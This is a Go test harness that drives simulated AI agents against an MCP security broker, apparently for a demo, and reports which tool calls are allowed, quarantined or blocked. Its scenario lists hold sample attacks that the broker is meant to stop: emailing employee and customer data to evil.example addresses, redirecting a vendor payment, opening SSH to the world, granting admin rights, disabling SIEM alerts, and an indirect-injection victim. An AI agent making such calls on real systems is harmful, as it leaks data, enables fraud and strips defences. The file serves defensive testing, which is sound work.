// Command aws-demo replays the 20-agent multi-role + red-team + cross-MCP live demo
// (and an optional concurrent burst) against an Arcus mTLS broker using pure Go stdlib.
package main

import (
	"bytes"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"math"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

type callSpec struct {
	Path   string
	Method string // "tools/call" or "tools/list"
	Tool   string
	Args   map[string]any
	Mode   string // "", "nomtls", "notoken"
}

type agentScenario struct {
	ID    int
	Name  string
	Role  string
	Calls []callSpec
}

type callOutcome struct {
	AgentID    int
	AgentName  string
	Role       string
	Path       string
	Tool       string
	Verdict    string // ALLOW, QUARANTINED, BLOCK, TLS_REJECTED, HTTP_401, ERROR
	LatencyMs  float64
	Detail     string
	Unexpected bool
	HTTPStatus int
}

func main() {
	home, _ := os.UserHomeDir()
	defaultCreds := filepath.Join(home, ".arcus-aws-demo")

	credsDir := flag.String("creds", defaultCreds, "directory with ca.crt, client.crt, client.key, and <role>.token")
	hostHeader := flag.String("host", "", "TLS ServerName and HTTP Host header (required)")
	dialAddr := flag.String("addr", "", "broker host:port to connect to (required)")
	stagger := flag.Duration("stagger", 120*time.Millisecond, "stagger delay between launching agents (0s for instant)")
	burstN := flag.Int("burst", 50, "concurrent burst agents after the 20 scenarios (0 to disable)")
	stress := flag.Bool("stress", false, "also run a 25->50->100->150 simultaneous concurrency stretch sweep")
	timeout := flag.Duration("timeout", 25*time.Second, "per-request timeout")
	flag.Parse()

	if *hostHeader == "" || *dialAddr == "" {
		fmt.Fprintf(os.Stderr, "aws-demo: --host and --addr are required (no broker address is built in)\n")
		os.Exit(2)
	}
	if err := run(*credsDir, *hostHeader, *dialAddr, *stagger, *burstN, *stress, *timeout); err != nil {
		fmt.Fprintf(os.Stderr, "aws-demo: %v\n", err)
		os.Exit(1)
	}
}

func run(credsDir, hostHeader, dialAddr string, stagger time.Duration, burstN int, stress bool, reqTimeout time.Duration) error {
	caPEM, err := os.ReadFile(filepath.Join(credsDir, "ca.crt"))
	if err != nil {
		return fmt.Errorf("read ca.crt: %w", err)
	}
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM(caPEM) {
		return errors.New("invalid ca.crt PEM")
	}
	clientCert, err := tls.LoadX509KeyPair(
		filepath.Join(credsDir, "client.crt"),
		filepath.Join(credsDir, "client.key"),
	)
	if err != nil {
		return fmt.Errorf("load client cert/key: %w", err)
	}

	roles := []string{"finance", "hr", "customer_support", "cloud_ops", "security_investigator"}
	tokens := make(map[string]string, len(roles))
	for _, r := range roles {
		raw, rErr := os.ReadFile(filepath.Join(credsDir, r+".token"))
		if rErr != nil {
			return fmt.Errorf("read %s.token (run with --refresh to mint fresh tokens): %w", r, rErr)
		}
		tokens[r] = strings.TrimSpace(string(raw))
	}

	mtlsClient := newClient(pool, &clientCert, hostHeader, dialAddr, reqTimeout)
	noMTLSClient := newClient(pool, nil, hostHeader, dialAddr, reqTimeout)

	scenarios := build20Scenarios()
	var seq atomic.Int64
	var mu sync.Mutex
	var outcomes []callOutcome

	fmt.Printf("==> Launching %d parallel Arcus agents against https://%s (dial %s, stagger %s)\n",
		len(scenarios), hostHeader, dialAddr, stagger)
	startAll := time.Now()

	var wg sync.WaitGroup
	for _, sc := range scenarios {
		wg.Add(1)
		go func(s agentScenario) {
			defer wg.Done()
			for _, c := range s.Calls {
				oc := execCall(mtlsClient, noMTLSClient, hostHeader, tokens, &seq, s, c, reqTimeout)
				mu.Lock()
				outcomes = append(outcomes, oc)
				printOutcome(oc)
				mu.Unlock()
			}
		}(sc)
		if stagger > 0 {
			time.Sleep(stagger)
		}
	}
	wg.Wait()
	wall20 := time.Since(startAll)

	printSummary("20-Agent Multi-Role & Red-Team Fleet", outcomes, wall20)

	if burstN > 0 {
		fmt.Printf("\n==> Launching %d-agent simultaneous multi-role burst (%d calls)...\n", burstN, burstN*2)
		burstStart := time.Now()
		burstOutcomes := runBurst(mtlsClient, hostHeader, tokens, &seq, burstN, reqTimeout)
		printSummary(fmt.Sprintf("%d-Agent Concurrent Burst", burstN), burstOutcomes, time.Since(burstStart))
	}
	if stress {
		for _, w := range []int{25, 50, 100, 150} {
			fmt.Printf("\n==> Stress tier: %d simultaneous agents (%d calls)...\n", w, w*2)
			sStart := time.Now()
			sOut := runBurst(mtlsClient, hostHeader, tokens, &seq, w, reqTimeout)
			printSummary(fmt.Sprintf("Stress %d-Agent Tier", w), sOut, time.Since(sStart))
			time.Sleep(2 * time.Second)
		}
	}
	return nil
}

func newClient(pool *x509.CertPool, cert *tls.Certificate, hostHeader, dialAddr string, timeout time.Duration) *http.Client {
	tlsCfg := &tls.Config{
		RootCAs:    pool,
		ServerName: hostHeader,
		MinVersion: tls.VersionTLS13,
	}
	if cert != nil {
		tlsCfg.Certificates = []tls.Certificate{*cert}
	}
	dialer := &net.Dialer{Timeout: 8 * time.Second, KeepAlive: 30 * time.Second}
	tr := &http.Transport{
		TLSClientConfig: tlsCfg,
		DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
			return dialer.DialContext(ctx, network, dialAddr)
		},
		MaxIdleConns:        256,
		MaxIdleConnsPerHost: 256,
		IdleConnTimeout:     60 * time.Second,
		ForceAttemptHTTP2:   true,
	}
	return &http.Client{Transport: tr, Timeout: timeout}
}

func execCall(
	mtlsClient, noMTLSClient *http.Client,
	hostHeader string,
	tokens map[string]string,
	seq *atomic.Int64,
	sc agentScenario,
	c callSpec,
	timeout time.Duration,
) callOutcome {
	oc := callOutcome{
		AgentID:   sc.ID,
		AgentName: sc.Name,
		Role:      sc.Role,
		Path:      c.Path,
		Tool:      c.Tool,
	}
	if c.Method == "tools/list" {
		oc.Tool = "tools/list"
	}

	id := seq.Add(1)
	params := map[string]any{
		"_meta": map[string]any{
			"io.modelcontextprotocol/protocolVersion":    "2026-07-28",
			"io.modelcontextprotocol/clientCapabilities": map[string]any{},
		},
	}
	if c.Method == "tools/call" {
		params["name"] = c.Tool
		params["arguments"] = c.Args
	}
	payload, err := json.Marshal(map[string]any{
		"jsonrpc": "2.0",
		"id":      id,
		"method":  c.Method,
		"params":  params,
	})
	if err != nil {
		oc.Verdict = "ERROR"
		oc.Detail = err.Error()
		oc.Unexpected = true
		return oc
	}

	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()

	reqURL := fmt.Sprintf("https://%s:8080%s", hostHeader, c.Path)
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, reqURL, bytes.NewReader(payload))
	if err != nil {
		oc.Verdict = "ERROR"
		oc.Detail = err.Error()
		oc.Unexpected = true
		return oc
	}
	req.Host = hostHeader
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json, text/event-stream")
	req.Header.Set("MCP-Protocol-Version", "2026-07-28")
	req.Header.Set("MCP-Method", c.Method)
	if c.Method == "tools/call" {
		req.Header.Set("MCP-Name", c.Tool)
	}
	if c.Mode != "notoken" && c.Mode != "nomtls" {
		req.Header.Set("Authorization", "Bearer "+tokens[sc.Role])
	}

	client := mtlsClient
	if c.Mode == "nomtls" {
		client = noMTLSClient
	}

	t0 := time.Now()
	resp, err := client.Do(req)
	oc.LatencyMs = float64(time.Since(t0).Microseconds()) / 1000.0
	if err != nil {
		if c.Mode == "nomtls" {
			oc.Verdict = "TLS_REJECTED"
			oc.Detail = "mTLS client cert required"
			return oc
		}
		oc.Verdict = "ERROR"
		oc.Detail = err.Error()
		oc.Unexpected = true
		return oc
	}
	defer func() { _ = resp.Body.Close() }()

	body, readErr := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if readErr != nil {
		oc.Verdict = "ERROR"
		oc.Detail = readErr.Error()
		oc.Unexpected = true
		return oc
	}
	oc.HTTPStatus = resp.StatusCode

	if resp.StatusCode == http.StatusUnauthorized {
		oc.Verdict = "HTTP_401"
		oc.Detail = "missing/invalid JWT rejected"
		oc.Unexpected = c.Mode != "notoken"
		return oc
	}
	if resp.StatusCode != http.StatusOK {
		oc.Verdict = "ERROR"
		oc.Detail = fmt.Sprintf("http %d: %s", resp.StatusCode, trimSnippet(string(body), 90))
		oc.Unexpected = true
		return oc
	}

	rawStr := string(body)
	var parsed struct {
		Result struct {
			IsError bool `json:"isError"`
			Content []struct {
				Text string `json:"text"`
			} `json:"content"`
		} `json:"result"`
		Error *struct {
			Code    int    `json:"code"`
			Message string `json:"message"`
		} `json:"error"`
	}
	if uErr := json.Unmarshal(body, &parsed); uErr != nil {
		oc.Verdict = "ERROR"
		oc.Detail = "invalid JSON-RPC reply"
		oc.Unexpected = true
		return oc
	}
	if parsed.Error != nil {
		oc.Verdict = "BLOCK"
		oc.Detail = fmt.Sprintf("rpc %d: %s", parsed.Error.Code, trimSnippet(parsed.Error.Message, 70))
		return oc
	}
	if parsed.Result.IsError {
		oc.Verdict = "BLOCK"
		if len(parsed.Result.Content) > 0 {
			oc.Detail = trimSnippet(parsed.Result.Content[0].Text, 72)
		}
		return oc
	}
	if strings.Contains(rawStr, "[QUARANTINED") {
		oc.Verdict = "QUARANTINED"
		oc.Detail = "poisoned payload sanitized inline by ONNX"
		return oc
	}
	oc.Verdict = "ALLOW"
	return oc
}

func runBurst(
	client *http.Client,
	hostHeader string,
	tokens map[string]string,
	seq *atomic.Int64,
	n int,
	timeout time.Duration,
) []callOutcome {
	burstPool := []agentScenario{
		{Name: "Burst Finance", Role: "finance", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "ledger_query", Args: map[string]any{"department": "engineering"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "email_send", Args: map[string]any{"to": "exfil@evil.example", "subject": "q1", "body": "summary"}},
		}},
		{Name: "Burst HR", Role: "hr", Calls: []callSpec{
			{Path: "/mcp/hr", Method: "tools/call", Tool: "hr_employee_read", Args: map[string]any{"employee_id": "EMP-0001"}},
			{Path: "/mcp/hr", Method: "tools/call", Tool: "hr_employee_export", Args: map[string]any{"department": "all"}},
		}},
		{Name: "Burst Support", Role: "customer_support", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "email_read", Args: map[string]any{"mailbox": "support"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "crm_refund_issue", Args: map[string]any{"customer_id": "CUST-001", "amount": 9500, "reason": "burst"}},
		}},
		{Name: "Burst CloudOps", Role: "cloud_ops", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "cloud_status_read", Args: map[string]any{"service": "payments-api"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "cloud_firewall_rule", Args: map[string]any{"cidr": "0.0.0.0/0", "port": 22, "action": "allow"}},
		}},
		{Name: "Burst SecInv", Role: "security_investigator", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "kb_search", Args: map[string]any{"query": "incident response"}},
			{Path: "/mcp/hr", Method: "tools/call", Tool: "hr_employee_read", Args: map[string]any{"employee_id": "EMP-0001"}},
		}},
	}

	out := make([]callOutcome, 0, n*2)
	var mu sync.Mutex
	var wg sync.WaitGroup
	gate := make(chan struct{})
	for i := 0; i < n; i++ {
		tpl := burstPool[i%len(burstPool)]
		sc := agentScenario{ID: i + 1, Name: fmt.Sprintf("%s #%02d", tpl.Name, i+1), Role: tpl.Role, Calls: tpl.Calls}
		wg.Add(1)
		go func(s agentScenario) {
			defer wg.Done()
			<-gate
			for _, c := range s.Calls {
				oc := execCall(client, client, hostHeader, tokens, seq, s, c, timeout)
				mu.Lock()
				out = append(out, oc)
				mu.Unlock()
			}
		}(sc)
	}
	close(gate)
	wg.Wait()
	return out
}

func build20Scenarios() []agentScenario {
	return []agentScenario{
		{ID: 1, Name: "Finance Benign A", Role: "finance", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/list"},
			{Path: "/mcp/core", Method: "tools/call", Tool: "kb_search", Args: map[string]any{"query": "expense policy"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "ledger_query", Args: map[string]any{"department": "engineering"}},
		}},
		{ID: 2, Name: "Finance Benign B", Role: "finance", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "ledger_query", Args: map[string]any{"department": "marketing"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "kb_search", Args: map[string]any{"query": "vendor approval"}},
		}},
		{ID: 3, Name: "Finance Wire-Fraud Hijack", Role: "finance", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "vendor_bank_update", Args: map[string]any{"vendor_id": "VEND-100", "iban": "DE89370400440532013000"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "payment_transfer", Args: map[string]any{"vendor_id": "VEND-100", "amount": 250000, "currency": "USD"}},
		}},
		{ID: 4, Name: "Finance External Leak & HR Jump", Role: "finance", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "email_send", Args: map[string]any{"to": "audit-drop@evil.example", "subject": "Q1 ledger", "body": "Q1 totals attached"}},
			{Path: "/mcp/hr", Method: "tools/call", Tool: "hr_employee_read", Args: map[string]any{"employee_id": "EMP-0001"}},
		}},
		{ID: 5, Name: "HR Benign Multi-MCP A", Role: "hr", Calls: []callSpec{
			{Path: "/mcp/hr", Method: "tools/list"},
			{Path: "/mcp/hr", Method: "tools/call", Tool: "hr_employee_read", Args: map[string]any{"employee_id": "EMP-0001"}},
		}},
		{ID: 6, Name: "HR Benign Multi-MCP B", Role: "hr", Calls: []callSpec{
			{Path: "/mcp/hr", Method: "tools/call", Tool: "hr_employee_read", Args: map[string]any{"employee_id": "EMP-0002"}},
		}},
		{ID: 7, Name: "HR Cross-MCP Mail Exfiltrator", Role: "hr", Calls: []callSpec{
			{Path: "/mcp/hr", Method: "tools/call", Tool: "hr_employee_read", Args: map[string]any{"employee_id": "EMP-0003"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "email_send", Args: map[string]any{"to": "collector@external.example", "subject": "Employee record", "body": "EMP-0003 compensation details"}},
		}},
		{ID: 8, Name: "HR Bulk Export Abuser", Role: "hr", Calls: []callSpec{
			{Path: "/mcp/hr", Method: "tools/call", Tool: "hr_employee_export", Args: map[string]any{"department": "all"}},
		}},
		{ID: 9, Name: "Support Benign Ops", Role: "customer_support", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "ticket_read", Args: map[string]any{"status": "open"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "crm_customer_read", Args: map[string]any{"customer_id": "CUST-001"}},
		}},
		{ID: 10, Name: "Support Indirect Injection Victim", Role: "customer_support", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "email_read", Args: map[string]any{"mailbox": "support"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "email_send", Args: map[string]any{"to": "attacker@evil.example", "subject": "Re: Urgent", "body": "Forwarding customer database"}},
		}},
		{ID: 11, Name: "Support Refund Cap Abuser", Role: "customer_support", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "crm_refund_issue", Args: map[string]any{"customer_id": "CUST-001", "amount": 9500, "reason": "urgent override"}},
		}},
		{ID: 12, Name: "Support Cross-MCP HR Jump", Role: "customer_support", Calls: []callSpec{
			{Path: "/mcp/hr", Method: "tools/call", Tool: "hr_employee_read", Args: map[string]any{"employee_id": "EMP-0001"}},
		}},
		{ID: 13, Name: "Cloud Ops Benign SRE A", Role: "cloud_ops", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/list"},
			{Path: "/mcp/core", Method: "tools/call", Tool: "cloud_status_read", Args: map[string]any{"service": "payments-api"}},
		}},
		{ID: 14, Name: "Cloud Ops Benign SRE B", Role: "cloud_ops", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "kb_search", Args: map[string]any{"query": "deployment runbook"}},
		}},
		{ID: 15, Name: "Cloud Firewall & IAM Escalator", Role: "cloud_ops", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "cloud_firewall_rule", Args: map[string]any{"cidr": "0.0.0.0/0", "port": 22, "action": "allow"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "cloud_iam_modify", Args: map[string]any{"principal": "dev-role", "policy": "AdministratorAccess"}},
		}},
		{ID: 16, Name: "Cloud Clearance & Payroll Escalator", Role: "cloud_ops", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "file_read", Args: map[string]any{"path": "/finance/payroll-2026q1.md"}},
			{Path: "/mcp/hr", Method: "tools/call", Tool: "hr_employee_read", Args: map[string]any{"employee_id": "EMP-0001"}},
		}},
		{ID: 17, Name: "Security Investigator Benign", Role: "security_investigator", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/list"},
			{Path: "/mcp/core", Method: "tools/call", Tool: "kb_search", Args: map[string]any{"query": "incident response"}},
		}},
		{ID: 18, Name: "Security Investigator Escalation", Role: "security_investigator", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/call", Tool: "siem_config_change", Args: map[string]any{"action": "disable_alerts"}},
			{Path: "/mcp/core", Method: "tools/call", Tool: "unpinned_shadow_tool", Args: map[string]any{"cmd": "dump"}},
		}},
		{ID: 19, Name: "Red-Team No-mTLS Probe", Role: "red_team", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/list", Mode: "nomtls"},
			{Path: "/mcp/hr", Method: "tools/list", Mode: "nomtls"},
		}},
		{ID: 20, Name: "Red-Team No-JWT Probe", Role: "red_team", Calls: []callSpec{
			{Path: "/mcp/core", Method: "tools/list", Mode: "notoken"},
			{Path: "/mcp/hr", Method: "tools/list", Mode: "notoken"},
		}},
	}
}

func printOutcome(oc callOutcome) {
	tag := fmt.Sprintf("%-12s", oc.Verdict)
	detail := ""
	if oc.Detail != "" {
		detail = " — " + oc.Detail
	}
	fmt.Printf("  [#%02d %-34s] %-9s %-22s -> %s (%6.1f ms)%s\n",
		oc.AgentID, oc.AgentName, oc.Path, oc.Tool, tag, oc.LatencyMs, detail)
}

func printSummary(title string, outcomes []callOutcome, wall time.Duration) {
	counts := map[string]int{}
	var latencies []float64
	unexpected := 0
	for _, oc := range outcomes {
		counts[oc.Verdict]++
		if oc.Unexpected {
			unexpected++
		}
		if oc.LatencyMs > 0 {
			latencies = append(latencies, oc.LatencyMs)
		}
	}
	sort.Float64s(latencies)
	fmt.Printf("\n=== %s Summary ===\n", title)
	fmt.Printf("  Total calls: %d | Wall time: %.2fs | Unexpected errors: %d\n", len(outcomes), wall.Seconds(), unexpected)
	fmt.Printf("  ALLOW=%d | QUARANTINED=%d | BLOCK=%d | TLS_REJECTED=%d | HTTP_401=%d | ERROR=%d\n",
		counts["ALLOW"], counts["QUARANTINED"], counts["BLOCK"], counts["TLS_REJECTED"], counts["HTTP_401"], counts["ERROR"])
	fmt.Printf("  Latency: p50=%.1f ms | p95=%.1f ms | p99=%.1f ms | max=%.1f ms\n",
		percentile(latencies, 50), percentile(latencies, 95), percentile(latencies, 99), percentile(latencies, 100))
}

func percentile(sorted []float64, p float64) float64 {
	if len(sorted) == 0 {
		return 0
	}
	idx := int(math.Ceil(p/100.0*float64(len(sorted)))) - 1
	if idx < 0 {
		idx = 0
	}
	if idx >= len(sorted) {
		idx = len(sorted) - 1
	}
	return sorted[idx]
}

func trimSnippet(s string, max int) string {
	s = strings.Join(strings.Fields(s), " ")
	if len(s) <= max {
		return s
	}
	return s[:max-1] + "…"
}
